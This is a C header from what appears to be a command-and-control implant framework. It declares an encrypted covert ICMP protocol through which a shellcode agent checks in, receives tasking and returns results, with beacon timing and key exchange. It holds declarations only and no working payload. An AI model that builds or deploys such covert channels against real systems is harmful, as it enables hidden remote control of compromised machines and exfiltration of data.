#ifndef SHELLCODE_PROTO_H
#define SHELLCODE_PROTO_H

/*
 * ICMP covert protocol for the listener shellcode.
 *
 * Implements the same wire format as our custom C agent:
 *   [MaskedTS:8] [Nonce:24] [AEAD ciphertext+MAC:N+16] [Padding:M]
 *
 * This allows the shellcode to communicate with our existing
 * ICMP listener on the server side without any server changes.
 */

#include <stdint.h>
#include "icmp_transport.h"
#include "pipe_ipc.h"

/* Protocol constants (must match agent/include/protocol.h) */
#define SC_PROTO_TIMESTAMP_SIZE    8
#define SC_PROTO_NONCE_SIZE        24
#define SC_PROTO_MAC_SIZE          16
#define SC_PROTO_INNER_HEADER_SIZE 8
#define SC_PROTO_OVERHEAD          (SC_PROTO_TIMESTAMP_SIZE + SC_PROTO_NONCE_SIZE + SC_PROTO_MAC_SIZE)
#define SC_ICMP_MAX_DATA_SIZE      1400
#define SC_MAX_PAYLOAD_PER_PACKET  (SC_ICMP_MAX_DATA_SIZE - SC_PROTO_OVERHEAD - SC_PROTO_INNER_HEADER_SIZE)

/* Message types */
#define SC_MSG_HEARTBEAT  0x00
#define SC_MSG_INIT_REQ   0x01
#define SC_MSG_INIT_RSP   0x02
#define SC_MSG_POLL       0x03
#define SC_MSG_DATA       0x04
#define SC_MSG_ACK        0x05
#define SC_MSG_CHECKIN    0x06
#define SC_MSG_TASKING    0x07
#define SC_MSG_RESULT         0x08
#define SC_MSG_CONFIG_UPDATE  0x09

/* Fragment flags */
#define SC_FLAG_FIRST_FRAG   0x01
#define SC_FLAG_LAST_FRAG    0x02
#define SC_FLAG_SINGLE       0x03
#define SC_FLAG_MORE_FRAGS   0x04

/* Crypto sizes */
#define SC_X25519_KEY_SIZE   32
#define SC_XCHACHA_KEY_SIZE  32
#define SC_SESSION_ID_SIZE   16
#define SC_PROTO_SEED_SIZE   32

/* Session context for the shellcode */
typedef struct {
    uint8_t  state;
    uint8_t  shared_secret[SC_XCHACHA_KEY_SIZE];
    uint8_t  local_private_key[SC_X25519_KEY_SIZE];
    uint8_t  local_public_key[SC_X25519_KEY_SIZE];
    uint8_t  remote_public_key[SC_X25519_KEY_SIZE];
    uint8_t  ts_mask[8];
    uint8_t  init_key[SC_XCHACHA_KEY_SIZE];
    uint32_t tx_counter;
    uint32_t rx_counter;
} sc_session_t;

/* Shellcode configuration (parsed from listener config TLV) */
typedef struct {
    char     server_ip[64];
    uint8_t  server_pubkey[SC_X25519_KEY_SIZE];
    uint8_t  protocol_seed[SC_PROTO_SEED_SIZE];
    uint32_t beacon_min_ms;
    uint32_t beacon_max_ms;
    uint8_t  session_id[SC_SESSION_ID_SIZE];
} sc_config_t;

/* Encode a protocol packet. Returns total length written to out_buf. */
int sc_proto_encode(sc_session_t *session, uint8_t msg_type, uint8_t flags,
                    const uint8_t *payload, uint16_t payload_len,
                    uint8_t *out_buf, uint16_t *out_len);

/* Decode a protocol packet. Returns 0 on success. */
typedef struct {
    uint32_t seq_num;
    uint8_t  msg_type;
    uint8_t  flags;
    uint16_t frag_id;
    uint16_t payload_len;
    uint8_t  payload[SC_MAX_PAYLOAD_PER_PACKET];
} sc_decoded_pkt_t;

int sc_proto_decode(sc_session_t *session, const uint8_t *data, uint16_t data_len,
                    sc_decoded_pkt_t *pkt);

/* Perform key exchange over ICMP. Returns 0 on success. */
int sc_key_exchange(sc_session_t *session, icmp_transport_t *icmp);

/* Parse listener config TLV into sc_config_t. */
int sc_parse_config(const uint8_t *config_data, uint32_t config_len, sc_config_t *config);

/* Derive protocol keys from seed. */
void sc_derive_keys(sc_session_t *session, const sc_config_t *config);

/* Generate random bytes using BCryptGenRandom. */
void sc_random_bytes(uint8_t *buf, uint32_t len);

#endif /* SHELLCODE_PROTO_H */
